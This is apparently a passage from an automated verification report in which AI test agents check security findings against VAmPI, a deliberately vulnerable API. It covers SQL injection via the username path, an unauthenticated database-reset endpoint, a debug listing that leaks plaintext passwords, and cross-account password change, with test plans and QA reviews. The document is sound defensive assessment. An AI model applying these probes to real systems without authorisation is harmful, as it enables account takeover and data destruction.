| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-639 · access control | clear | 2026-12-24 14:48 UTC | [F-011](../assessment/appsec-assessment-vampi-standard.html#t-011) |

**Why not confirmed:** No proof: only account-1 sent requests; the comparison with another account is missing.

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 6 | `GET /users/v1/_debug/whoami` | account-1 | 404, 205 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/users/v1/{username}/password` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 1 HTTP response. Request entries without a recorded response: 1.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** No proof: only account-1 sent requests; the comparison with another account is missing.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /users/v1/{username}/password

the agent said: "The password-change endpoint updates the user named in the path rather than the token subject, letting account-1 change account-2's password."
```

</details>

Cross-run key `api_views/users.py|CWE-639` · files: `evidence/T-011-053d26d0f0b080ff-poc.har`, `evidence/T-011-053d26d0f0b080ff-password-change-allowed-for-any-user-http-1.png`

##### 🟨 Variant variant-002

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-639 · access control | needs-attention | 2026-12-24 14:49 UTC | [F-011](../assessment/appsec-assessment-vampi-standard.html#t-011) |

**Why not confirmed:** Not possible: the input is the Authorization header, and the Verifier sends no custom headers.

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — No HTTP request was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Not possible: the input is the Authorization header, and the Verifier sends no custom headers.

Cross-run key `api_views/users.py|CWE-639`

<a id="t-012"></a>
#### 🟨 T-012 · Debug listing exposes all users and passwords — api_views/users.py:25

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-862 · access control | clear | 2026-12-24 14:51 UTC | [F-012](../assessment/appsec-assessment-vampi-standard.html#t-012) |

**Why not confirmed:** No proof: the agent's confirmation failed the proof check: a confirmed verdict must cite at least two steps in proof_steps.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **11** | `GET /users/v1/_debug` | anonymous | 200, 382 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-012-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 11, which is not an exact quote from its recorded answer; mark 1, which is not in the answer shown of step 11.

```text
Test agent's account: An unauthenticated GET to the debug listing endpoint returned every user's plaintext password, email, and admin flag, with no login or token required.
```

**Attack · step 11** · `GET /users/v1/_debug` as anonymous → 200, 382 bytes

```text
Test agent: Unauthenticated GET to /users/v1/_debug
```

```http
GET /users/v1/_debug HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 1 HTTP response.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** No proof: the agent's confirmation failed the proof check: a confirmed verdict must cite at least two steps in proof_steps.

Cross-run key `api_views/users.py|CWE-862` · files: `evidence/T-012-poc.har`, `evidence/T-012-debug-listing-exposes-all-users-and-passwords-http-1.png` · [test details](#details-t-012)

## Appendix: test details

The test agent's plan and own words and the evidence review, per finding. They are not proof: a verdict rests only on the steps the Verifier checked.

<a id="details-t-001"></a>
<details>
<summary>T-001: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /users/v1/{username}
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 16
  path: /users/v1/{username}
  hypothesis: The username path segment is interpolated unescaped into a SQL query, allowing a UNION SELECT to inject
    a marker value returned in the response.
```

**Test agent's explanation** (not proof)

```text
The error-probe showed an unbalanced single quote breaks the SQL query (engine error) while the balanced counterpart does not, confirming unescaped interpolation. A follow-up UNION SELECT marker injection via the username path segment returned distinct, stable marker-dependent responses across baseline/true/false pairs, proving the attacker-controlled path segment is executed as SQL and its result reflected, matching the finding's described UNION SELECT read primitive.
```

**Other observations** (not verified)

```text
The /users/v1/{username} endpoint is unauthenticated and vulnerable by default (vuln=1).
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Needs-attention after 1 of 2 correction rounds and 2 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-001-bfdc41ab0eece214-sql-injection-in-user-lookup-by-username-http-2.png`, `evidence/T-001-bfdc41ab0eece214-sql-injection-in-user-lookup-by-username-http-3.png`.

```text
The remaining issues concern what the Verifier renders itself; the test agent cannot change them, so no correction round was started.

Open issues:
- variant-001: The Verifier-composed overview panel labels step 19/22 as a 'false condition' and frames the test as true/false boolean branching, but this is a UNION-based injection where both markers are reflected identically as a randomized control, no…
```

</details>

<a id="details-t-004"></a>
<details>
<summary>T-004: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
The finding's evidence (models/user_model.py:73, api_views/users.py:47) traces a raw-SQL sink reached via get_by_username, and the only route mapping to that handler, GET /users/v1/{username} from openapi3.yml, was confirmed live and returning user data for a baseline username (step 7). However, the finding declares no variants, test_resources, or injection_inputs, and both plan_test (steps 4,5,8) and derive_request (step 6) were refused because this route is not registered as one of the finding's declared/operator-evidenced routes for injection testing purposes. Without an accepted plan, the Verifier's control-character probe could not run, so no boolean or error-based behavioural difference could be established. This is a missing-prerequisite situation (unresolved route mapping, as the unknowns field itself states), not evidence that the sink is unexploitable; it must be reported as inconclusive rather than confirmed or not-reproducible.
```

**Other observations** (not verified)

```text
openapi3.yml declares GET /users/v1/{username} -> api_views.users.get_by_username, which calls the vulnerable User.get_user sink at models/user_model.py:73
A baseline GET to /users/v1/name1 succeeded (200) returning the expected user record, confirming the route is live
The verification tooling refused to accept an injection plan or derived request against this route, citing it as not a declared/evidenced route for this finding, preventing the required control-character probe and boolean true/false experiment from running
Prerequisite read: GET /users/v1/name1, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 3 (observed). openapi3.yml confirms GET /users/v1/{username} maps to get_by_username, the handler that calls the raw-SQL sink.
QA interpretation from review 1. Step 7 (observed). The route is live and returns a valid baseline response for username=name1, establishing reachability of the handler.
QA interpretation from review 1. Step 5 (open). plan_test and derive_request for boolean injection on this path were repeatedly refused as not matching an operator-declared route/resource for this finding, so no injection probe could be sent to distinguish true/false behavior.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-005"></a>
<details>
<summary>T-005: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /createdb
  hypothesis: GET /createdb requires no authentication, allowing any caller to reset the database; comparing a signed-in
    account to no credentials should yield identical access.
```

**Test agent's explanation** (not proof)

```text
GET /createdb returned identical 200 responses both as an authenticated account and with no credentials at all, while a random neighboring path returned 404. This confirms the endpoint requires no authentication, matching the CWE-306 finding that any caller can trigger the database reset/reseed logic.
```

**Other observations** (not verified)

```text
The endpoint's actual destructive effect (db.drop_all/create_all) was not separately triggered as a distinct write beyond the comparison GETs, per the proof method used.
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 2 (observed). GET /createdb with a signed-in account-1 token returns 200 with identical length to the unauthenticated request, showing the JWT made no difference to access.
QA interpretation from review 1. Step 3 (observed). GET /createdb with no credentials returns 200 and successfully runs the database reset/reseed, confirming the destructive action executes for an anonymous caller.
QA interpretation from review 1. Step 4 (observed). A neighboring nonexistent control path returns 404, showing the server does distinguish valid from invalid routes, so the 200 on /createdb is not a generic catch-all response.
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-005-unauthenticated-database-reset-endpoint-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-006"></a>
<details>
<summary>T-006: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /users/v1/_debug
  hypothesis: The debug endpoint returns all users' plaintext passwords to any caller, including without credentials,
    which should require admin or no access at all.
```

**Test agent's explanation** (not proof)

```text
The debug endpoint returned identical 200 responses with content to an authenticated account and to an unauthenticated caller, while a random neighboring path returned 404. This confirms the endpoint requires no authentication, exposing all users' data including plaintext passwords to any caller.
```

**Other observations** (not verified)

```text
Response body was withheld in the tool output but status/length matched exactly between authenticated and unauthenticated requests.
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 3 (observed). Unauthenticated GET /users/v1/_debug returned 200 with full user list including usernames, emails, admin flags and password fields for all accounts.
QA interpretation from review 1. Step 2 (observed). Authenticated (account-1) request to the same path returned an identical 200/length-382 response, showing the endpoint behaves the same regardless of credentials.
QA interpretation from review 1. Step 4 (observed). A neighboring nonexistent path returned 404, confirming the 200 on _debug is not a generic catch-all response.
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-006-unauthenticated-debug-endpoint-exposes-passwords-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-022"></a>
<details>
<summary>T-022: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 4
  path: /users/v1/name1
  hypothesis: GET /users/v1/{username} returns the named user's email without any authentication, same as an authenticated
    account would see.
```

**Test agent's explanation** (not proof)

```text
GET /users/v1/name1 returns identical 200 responses with username and email whether requested by admin-1, account-1, account-2, or without any credentials at all. A random path returns 404, confirming the endpoint is reachable and the identical response is not a generic fallback. This demonstrates unauthenticated access to any user's profile data (email), matching the finding.
```

**Other observations** (not verified)

```text
Step 2 debug endpoint also exposed full user list including admin flag, but out of scope for this finding.
Prerequisite read: GET /users/v1/_debug, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 8 (observed). Unauthenticated GET /users/v1/name1 returns the same 200 body (username+email) as requests made with admin-1, account-1, and account-2 credentials (steps 5-7), confirming no access-control differentiation by authentication state.
QA interpretation from review 1. Step 9 (observed). A random/unknown username returns 404, establishing the endpoint is reachable and the identical 200 response in step 8 is not a generic fallback but a genuine data disclosure.
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-022-3ee03b8b58c52d18-unauthenticated-lookup-of-any-user-s-profile-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-010"></a>
<details>
<summary>T-010 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
Variant-001 requires setting a custom Authorization header directly on the path request to test cross-identity access, which the available tooling explicitly cannot do (plan_test refused twice citing unavailable capability 'header', matching the finding's own declared proof_limitation). The source at api_views/books.py:51 shows an owner-filter is bypassed only when vuln flag is set, confirming the code path exists, but no runtime request could be constructed to exercise it for this variant since plan_test (required to get an accepted owner plan and create a marked test resource) cannot proceed without the header capability, and writes/preparation routes require that accepted plan. No http_request was sent because without an accepted plan no test resource could be created or read back to prove cross-identity exposure for this specific variant; sending ad hoc requests without a resource/plan would not constitute valid proof per the access-control proof rules.
```

**Other observations** (not verified)

```text
Source review (step 2) confirms the vulnerable owner-less query exists at api_views/books.py:51 under vuln=1, but this is source evidence only, not runtime proof.
Two plan_test attempts (steps 1 and 3) were refused due to the 'header' capability being unavailable to this run's tools, consistent with the finding's declared proof_limitations.
This run's capability gap prevents constructing the declared variant-001 request; other variants of this finding are verified in separate runs per the task instructions.
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 1 (observed). plan_test refused variant-001 citing unavailable 'header' capability, blocking the cross-identity authorization contrast test.
QA interpretation from review 1. Step 2 (observed). Source review confirms get_by_title at books.py:51 performs an unfiltered title-only query when vuln is true, and an owner-scoped query otherwise, consistent with the alleged BOLA.
QA interpretation from review 1. Step 3 (open). A second plan_test attempt with slightly different args was refused for the same missing header capability; whether http_request could bypass this limitation remains untested.
QA interpretation from review 2. Step 2 (observed). Source confirms get_by_title at books.py:51 performs an unfiltered-by-owner query when vuln is true, returning secret_content and owner for any book_title regardless of requester identity.
QA interpretation from review 2. Step 1 (open). plan_test was refused twice for lacking header capability; it remains open whether http_request/derive_request could bypass this by accepting an explicit Authorization header directly.

The agent only invoked plan_test for variant-001 and stopped after two refusals citing missing 'header' capability. The proof_contract lists http_request and derive_request as separate available actions, which may allow directly setting an Authorization header on a GET request without going through plan_test's capability gate. No attempt via http_request/derive_request with an explicit Authorization header (using a token obtained for account-1 or account-2) was shown in the transcript before concluding inconclusive.
Follow-up question: Can http_request or derive_request be used to send GET /books/v1/{book_title} with an explicit Authorization header value (a token already obtained for account-1), targeting a book_title known to belong to account-2, to directly observe whether the response leaks account-2's secret/owner fields?
```

</details>
<details>
<summary>T-010 · variant variant-002: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
Variant-002 requires setting a custom Authorization header on GET /books/v1/{book_title}; the test tooling has no capability to set custom headers, and plan_test twice refused this variant as needing an unavailable 'header' capability. The role-based http_request mechanism applies role authentication internally but plan_test's access-control proof flow for this specific variant is gated on the declared header input and cannot be bypassed by omitting the variant label (same refusal recurred). No alternative evidenced route or mechanism was found to exercise this cross-owner lookup without that capability, so the proof cannot be constructed within the available tools.
```

**Other observations** (not verified)

```text
plan_test refused variant-002 twice citing unavailable 'header' capability, consistent with the finding's own stated proof_limitations.
No alternative evidenced request path for authenticating the GET /books/v1/{book_title} lookup without a custom header was found.
```

#### Technical QA

needs-attention. 1 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
The finding's three technical QA judgments have been used.
QA interpretation from review 1. Step 1 (observed). plan_test refused with capability 'header' unavailable for variant-002 when explicitly requesting header-setting capability.
QA interpretation from review 1. Step 2 (observed). Second plan_test attempt without capability override also refused identically, confirming the tool rejects explicit header-based plans, but no attempt was made using the standard identity/bearer-auth mechanism noted elsewhere in the app's data flows (df-003) to reach the same route.

The test agent only tried plan_test with an explicit 'header' capability request and stopped after two refusals. The proof_contract itself flags that the declared custom-header input needs 'an evidenced alternative,' implying the normal bearer-auth mechanism (identities account-1/account-2 authenticating via login, with their tokens applied automatically by http_request/derive_request) should have been tried instead of asking the tool to set a raw Authorization header as a path-plan parameter.
Follow-up question: Can you retry plan_test or derive_request for variant-002 using the account-1 and account-2 identities' normal authenticated session (as used elsewhere for bearer-authenticated routes in this app) rather than declaring 'header' as a capability, to see whether the GET /books/v1/{book_title} cross-owner request can be issued through the standard identity-based auth flow?
```

</details>
<details>
<summary>T-010: evidence review</summary>

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-011"></a>
<details>
<summary>T-011 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 4
  path: /users/v1/{username}/password
  hypothesis: The password-change endpoint updates the user named in the path rather than the token subject, letting
    account-1 change account-2's password.
```

**Test agent's explanation** (not proof)

```text
The plan required creating a marker-bearing record and then a cross-account PUT to the password endpoint naming that record, followed by an owner read-back. No evidenced registration/creation route was available (derive_request was refused since it required a read_source citation, not a search_source hit), and the only executed write attempt (step 7) was refused by the controller because it named an existing record (account-1) in the path, which is disallowed without a valid change-plan sequence. No cross-identity write was ever actually sent to the target, so the core hypothesis (that the password endpoint trusts the path username over the token subject) was never exercised against the live target. Budget is exhausted (1 decision remaining), preventing further resolution.
```

**Other observations** (not verified)

```text
Source at api_views/users.py:187 shows an 'if vuln' branch that updates User.query.filter_by(username=username) directly from the path, which textually matches the finding, but this is a source reading, not runtime proof.
No registration/user-creation route was evidenced via read_source, so the required preparation step for the access-control write proof could not be executed.
The single write attempt was refused by the controller for naming an existing record in the path, consistent with proof rules; no alternative route was found in the remaining budget.
Prerequisite read: GET /users/v1/_debug/whoami, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

clear. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 4 (open). plan_test defined the required sequence (owner write with marker, change by another role with second_marker, owner read) but this sequence was never executed as actual http_request calls.
QA interpretation from review 1. Step 7 (observed). The only attempted write was account-1 targeting its own existing username, which the harness refused as naming an existing record outside the creation flow; it did not test the cross-account hypothesis at all.
QA interpretation from review 2. Step 7 (observed). The only executed write attempt targeted account-1's own existing record and was refused by the harness as disallowed (naming an existing record outside a valid change-plan sequence), so it could not test the cross-account hypothesis.
QA interpretation from review 2. Step 11 (open). An attempt to derive a registration request to create a fresh marked record was refused because derive_request requires a read_source citation of the declaring route, which was not available; no marker record was ever created to support a cross-account password-change proof.
```

</details>
<details>
<summary>T-011 · variant variant-002: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
The variant under test (variant-002) requires a custom Authorization header input per its declared schema, which the available test tools cannot set as a raw header capability. plan_test was attempted twice with the access-control proof structure for this exact variant and both times was refused by the controller as requiring an unavailable 'header' capability. QA feedback suggested role-based auth could substitute, but the controller's refusal is based on the variant's declared request schema, and no override path was offered — retrying identical plan_test calls is disallowed after reaching the attempt limit. No HTTP request to /users/v1/{username}/password was ever sent, so there is no runtime evidence either confirming or refuting the cross-identity password overwrite for this specific variant. This is a missing prerequisite (declared custom header capability unavailable to the test tooling), not a negative finding about the target's behavior.
```

**Other observations** (not verified)

```text
Source at api_views/users.py:187 (update_password) shows vuln=1 branch updates User.query.filter_by(username=username) directly from the path, with no check that username matches resp['sub'] — consistent with the finding's description, but this is a source read, not runtime proof.
plan_test for variant-002 was refused twice (steps 2 and 4) due to the variant declaring Authorization as an unavailable 'header' input capability.
This run is scoped to variant-002 only; other variants of T-011 are verified in separate runs.
```

#### Technical QA

needs-attention. 1 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
The finding's three technical QA judgments have been used.
QA interpretation from review 1. Step 1 (observed). Source at api_views/users.py confirms update_password branches on vuln flag: when true it updates the path-named user without comparing to token subject, establishing the vulnerable code path exists as described.
QA interpretation from review 1. Step 2 (open). plan_test refused the only concrete test attempt for this variant, citing an unavailable 'header' capability for Authorization, so no request was ever sent to the target and the hypothesis remains unexercised.

The variant's request schema lists Authorization as a generic 'header' input, and plan_test refused the whole test as needing an unavailable 'header' capability. But sibling instances of this same finding rely on the identical bearer-JWT auth already used successfully elsewhere (df-003, token_validator), and the finding's identities (account-1, account-2, admin-1) are presumably supplied via role-based auth tokens, not a raw custom header. No request was ever sent to the target; rejection was based on schema declaration, not a genuine missing capability.
Follow-up question: Can the test be re-planned using standard role-based identity auth (account-1 token acting on account-2's username in the path) instead of declaring Authorization as a raw 'header' input, so the cross-identity password-overwrite hypothesis is actually exercised before concluding inconclusive?
```

</details>
<details>
<summary>T-011: evidence review</summary>

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-012"></a>
<details>
<summary>T-012: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
indicative, not proven: a confirmed verdict must cite at least two steps in proof_steps. Agent's claim: The debug handler at api_views/users.py:25, registered at /users/v1/_debug (openapi3.yml line 88, operationId api_views.users.debug), calls User.get_all_users_debug() directly with no call to token_validator, unlike me() which does validate. A request to /users/v1/_debug sent without any credentials or role returned HTTP 200 with the full list of all three users including username, email, admin flag, and plaintext password for every account (name1, name2, and the admin account). This demonstrates that any unauthenticated caller can retrieve all accounts' credentials, matching the finding's description exactly and enabling full account takeover.
```

**Other observations** (not verified)

```text
Source confirms debug() has no token_validator call while me() does, consistent with the observed unauthenticated bypass.
Prerequisite read: GET /users/v1/_debug, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 11 (observed). Unauthenticated GET to /users/v1/_debug (route confirmed via openapi3.yml and handler source) returned HTTP 200 with plaintext passwords, emails, and admin flags for all three accounts, matching the finding's claim of missing authorization on the debug handler.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>
